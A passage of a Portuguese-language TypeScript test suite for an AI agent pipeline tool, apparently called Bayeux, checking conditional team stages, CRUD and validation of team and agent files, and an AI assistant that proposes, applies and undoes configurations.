    expect(ux.ferramentasPermitidas).toEqual(['Read', 'Grep', 'Glob']);
    expect(ux.modelo).toBe('haiku');
    expect(ux.promptSistema).toMatch(/Você cuida só da etapa \*\*UX e acessibilidade\*\*/);
    expect(ux.promptSistema).toMatch(/skill `padroes-ui`/);
    expect(ux.promptSistema).toMatch(/pacote `tailwind` \(versão 4\)/);
    expect(ux.promptSistema).toMatch(/Olhe as telas alteradas/);
    expect(ux.promptSistema).toMatch(/arquivo: "ux\.md"/);
    // A execução recebe o motivo da UX ao voltar.
    expect(c.fake.chamadas.some((x) => /<retorno>[\s\S]*foco visível/.test(x.mensagem))).toBe(true);
  });

  it('etapa com condição que não bate fica pulada, com o motivo, e o bastão segue', async () => {
    const c = await cenario(ROTEIRO_DIRETO);
    await equipeNoProjeto(
      c,
      'condicional',
      [
        'nome: condicional',
        'etapas:',
        '  - estudo: { agente: analista, quando: { complexidade: [complexa] } }',
        '  - execucao: { agente: dev }',
        '  - seguranca: { agente: revisor-seguranca, se_reprovar: execucao, quando: { caminhos: ["src/auth/**"] } }',
        '  - revisao: { agente: revisor, se_reprovar: execucao }',
        '  - testes: { agente: testador, se_falhar: execucao }',
      ].join('\n'),
    );
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId, { equipe: 'condicional' });
    const fim = await esperarEstado(c, tarefaId, 'concluida');
    expect(fim.rodadas.map((x) => x.etapa)).toEqual(['execucao', 'revisao', 'testes']);
    const d = await tarefa(c, tarefaId);
    expect(d.etapas.find((e) => e.etapa === 'estudo')).toMatchObject({ status: 'pulada', motivo: expect.stringMatching(/complexidade complexa/) });
    expect(d.etapas.find((e) => e.etapa === 'seguranca')).toMatchObject({ status: 'pulada', motivo: expect.stringMatching(/src\/auth/) });
  });

  it('cria, edita, valida e apaga equipes; personaliza e volta ao padrão de um agente embutido', async () => {
    const c = await cenario();
    const base = `/projetos/${c.projetoId}`;
    const criada = EquipeDoProjeto.parse((await c.http.post(`${base}/equipes`).set(c.amb.auth).send({ id: 'rapida', modelo: 'enxuta' }).expect(201)).body);
    expect(criada.equipes.find((e) => e.id === 'rapida')?.equipe?.etapas.map((e) => e.agente)).toEqual(['dev-completo', 'revisor']);
    await c.http.post(`${base}/equipes`).set(c.amb.auth).send({ id: 'rapida' }).expect(409);

    // YAML inválido não grava e devolve os erros; a validação sem gravar diz o mesmo.
    const ruim = 'nome: rapida\netapas:\n  - estudo: { agente: analista }\n';
    const r400 = await c.http.put(`${base}/equipes/rapida`).set(c.amb.auth).send({ yaml: ruim }).expect(400);
    expect(JSON.stringify(r400.body)).toMatch(/pelo menos uma etapa de escrita/);
    const v = (await c.http.post(`${base}/equipes/validar`).set(c.amb.auth).send({ yaml: 'nome: x\netapas:\n  - execucao: { agente: ninguem }\n' }).expect(200)).body;
    expect(v.erros.join(' ')).toMatch(/"ninguem" não existe/);

    // Pelo formulário (objeto) também grava.
    const equipe = criada.equipes.find((e) => e.id === 'rapida')!.equipe!;
    const editada = EquipeDoProjeto.parse(
      (await c.http.put(`${base}/equipes/rapida`).set(c.amb.auth).send({ equipe: { ...equipe, maxRetornos: 1 } }).expect(200)).body,
    );
    expect(editada.equipes.find((e) => e.id === 'rapida')?.equipe?.maxRetornos).toBe(1);
    expect(editada.equipes.find((e) => e.id === 'rapida')?.yaml).toMatch(/max_retornos: 1/);

    // A padrão do projeto não pode ser apagada.
    await c.http.put(`${base}/equipe`).set(c.amb.auth).send({ padrao: 'rapida' }).expect(200);
    await c.http.delete(`${base}/equipes/rapida`).set(c.amb.auth).expect(409);
    await c.http.put(`${base}/equipe`).set(c.amb.auth).send({ padrao: null }).expect(200);
    await c.http.delete(`${base}/equipes/rapida`).set(c.amb.auth).expect(200);

    // Agentes: embutidos à vista; personalizar copia para o projeto; voltar ao padrão apaga a cópia.
    let a = AgentesDoProjeto.parse((await c.http.get(`${base}/agentes-equipe`).set(c.amb.auth).expect(200)).body);
    expect(a.agentes.find((x) => x.id === 'dev-completo')).toMatchObject({ origem: 'embutido', modelo: null });
    expect(a.agentes.find((x) => x.id === 'testador')).toMatchObject({ modelo: 'haiku', usadoEm: ['padrao (Bayeux)'] });
    a = AgentesDoProjeto.parse((await c.http.post(`${base}/agentes-equipe/revisor/personalizar`).set(c.amb.auth).expect(200)).body);
    expect(a.agentes.find((x) => x.id === 'revisor')?.origem).toBe('personalizado');
    expect(await readFile(join(c.pasta, '.bayeux', 'agentes', 'revisor.md'), 'utf8')).toMatch(/papel: Revisa o diff/);
    a = AgentesDoProjeto.parse((await c.http.delete(`${base}/agentes-equipe/revisor`).set(c.amb.auth).expect(200)).body);
    expect(a.agentes.find((x) => x.id === 'revisor')?.origem).toBe('embutido');
    expect(await existe(join(c.pasta, '.bayeux', 'agentes', 'revisor.md'))).toBe(false);

    // Agente novo, inválido não grava; em uso numa equipe não pode ser apagado.
    await c.http.put(`${base}/agentes-equipe/redator`).set(c.amb.auth).send({ texto: '---\nfoo: 1\n---\n' }).expect(400);
    await c.http
      .put(`${base}/agentes-equipe/redator`)
      .set(c.amb.auth)
      .send({ texto: '---\npapel: Escreve a documentação.\nferramentas: [leitura, escrita]\n---\nSeja breve.\n' })
      .expect(200);
    await equipeNoProjeto(c, 'docs', 'nome: docs\netapas:\n  - execucao: { agente: dev }\n  - documentacao: { tipo: escrita, agente: redator }\n');
    await c.http.delete(`${base}/agentes-equipe/redator`).set(c.amb.auth).expect(409);
  });

  it('a equipe enxuta roda com o dev-completo e a revisão entrega', async () => {
    const c = await cenario({ ...ROTEIRO_DIRETO, porEtapa: { ...ROTEIRO_DIRETO.porEtapa, revisao: [revisaoQueEntrega] } });
    await c.http.post(`/projetos/${c.projetoId}/equipes`).set(c.amb.auth).send({ id: 'enxuta', modelo: 'enxuta' }).expect(201);
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId, { equipe: 'enxuta' });
    const fim = await esperarEstado(c, tarefaId, 'concluida');
    expect(fim.rodadas.map((x) => `${x.etapa}:${x.agente}`)).toEqual(['execucao:dev-completo', 'revisao:revisor']);
    expect(c.fake.opcoesRecebidas.find((o) => o.etapa === 'execucao')!.promptSistema).toMatch(/Não há etapa de estudo antes de você/);
    expect((await tarefa(c, tarefaId)).tarefa.status).toBe('para-revisar');
  });
});

describe('montar com IA (assistente, ajuste da v0.10)', () => {
  const conversa = (body: unknown) => ConversaAssistente.parse(body);

  it('propõe a equipe e o agente novo; aplicar grava os dois; desfazer volta ao que havia', async () => {
    const c = await cenario();
    const base = '/assistente/conversas';
    let conv = conversa((await c.http.post(base).set(c.amb.auth).send({ escopo: 'equipe', projetoId: c.projetoId }).expect(201)).body);

    // Pergunta antes de propor.
    conv = conversa((await c.http.post(`${base}/${conv.id}/mensagens`).set(c.amb.auth).send({ texto: 'quero UX, pergunte o que faltar' }).expect(200)).body);
    expect(conv.mensagens.map((m) => m.papel)).toEqual(['usuario', 'assistente']);
    expect(conv.propostas).toHaveLength(0);

    conv = conversa(
      (await c.http.post(`${base}/${conv.id}/mensagens`).set(c.amb.auth).send({ texto: 'Nas telas do front.', rascunho: 'nome: x' }).expect(200)).body,
    );
    expect(conv.propostas.map((p) => `${p.tipo}:${p.id}:${p.erros.length}`)).toEqual(['agente:revisor-ux:0', 'equipe:com-ux:0']);
    expect(conv.mensagens.at(-1)).toMatchObject({ papel: 'assistente', propostas: [0, 1] });
    expect(conv.mensagens.at(-1)?.texto).not.toMatch(/<proposta/);
    // O prompt leva o catálogo, o rascunho e o histórico, como dado.
    const ultimo = c.fake.resumos.at(-1)!;
    expect(ultimo.sistema).toMatch(/### Agentes[\s\S]*dev-completo/);
    expect(ultimo.prompt).toMatch(/<rascunho>\nnome: x\n<\/rascunho>/);
    expect(ultimo.prompt).toMatch(/<historico>[\s\S]*pergunte/);
    expect(ultimo.modelo).toBe('sonnet');

    // Aplicar a equipe grava também o agente novo da mesma resposta.
    conv = conversa((await c.http.post(`${base}/${conv.id}/propostas/1/aplicar`).set(c.amb.auth).expect(200)).body);
    expect(conv.propostas.map((p) => p.estado)).toEqual(['aplicada', 'aplicada']);
    expect(await readFile(join(c.pasta, '.bayeux', 'equipes', 'com-ux.yaml'), 'utf8')).toMatch(/tipo: julgamento/);
    expect(await readFile(join(c.pasta, '.bayeux', 'agentes', 'revisor-ux.md'), 'utf8')).toMatch(/max_voltas: 10/);
    const estado = EquipeDoProjeto.parse((await c.http.get(`/projetos/${c.projetoId}/equipe`).set(c.amb.auth).expect(200)).body);
    expect(estado.equipes.find((e) => e.id === 'com-ux')?.erros).toEqual([]);

    // Desfazer a equipe apaga o arquivo (não existia antes); o agente continua.
    conv = conversa((await c.http.post(`${base}/${conv.id}/propostas/1/desfazer`).set(c.amb.auth).expect(200)).body);
    expect(conv.propostas[1]?.estado).toBe('desfeita');
    expect(await existe(join(c.pasta, '.bayeux', 'equipes', 'com-ux.yaml'))).toBe(false);
    expect(await existe(join(c.pasta, '.bayeux', 'agentes', 'revisor-ux.md'))).toBe(true);

    // Gasto registrado como "Montar com IA".
    const porEtapa = (await c.http.get('/uso?agrupar=etapa&dias=1').set(c.amb.auth).expect(200)).body as { grupos: { chave: string }[] };
    expect(porEtapa.grupos.map((g) => g.chave)).toContain('assistente');
  });

  it('proposta inválida ganha uma correção automática com os erros', async () => {
    const c = await cenario();
    const base = '/assistente/conversas';
    let conv = conversa((await c.http.post(base).set(c.amb.auth).send({ escopo: 'equipe', projetoId: c.projetoId, alvo: 'minha' }).expect(201)).body);
    const antes = c.fake.resumos.length;
    conv = conversa((await c.http.post(`${base}/${conv.id}/mensagens`).set(c.amb.auth).send({ texto: 'UX por favor fake-invalida' }).expect(200)).body);
    expect(c.fake.resumos.length - antes).toBe(2);
    expect(c.fake.resumos.at(-1)!.prompt).toMatch(/<erros>[\s\S]*diga o tipo da etapa/);
    expect(conv.propostas.find((p) => p.tipo === 'equipe')).toMatchObject({ id: 'minha', erros: [] });
  });

  it('no editor de agente, propõe o agente em edição; na Biblioteca, não grava no projeto', async () => {
    const c = await cenario();
    const base = '/assistente/conversas';
    let conv = conversa((await c.http.post(base).set(c.amb.auth).send({ escopo: 'agente', projetoId: c.projetoId, alvo: 'revisor' }).expect(201)).body);
    conv = conversa((await c.http.post(`${base}/${conv.id}/mensagens`).set(c.amb.auth).send({ texto: 'Mais foco em acessibilidade.' }).expect(200)).body);
    expect(conv.propostas.map((p) => `${p.tipo}:${p.id}`)).toEqual(['agente:revisor']);

    let bib = conversa((await c.http.post(base).set(c.amb.auth).send({ escopo: 'equipe', destino: 'biblioteca' }).expect(201)).body);
    bib = conversa((await c.http.post(`${base}/${bib.id}/mensagens`).set(c.amb.auth).send({ texto: 'Equipe com UX.' }).expect(200)).body);
    expect(bib.propostas.find((p) => p.tipo === 'equipe')?.erros).toEqual([]);
    await c.http.post(`${base}/${bib.id}/propostas/1/aplicar`).set(c.amb.auth).expect(400);
  });
});

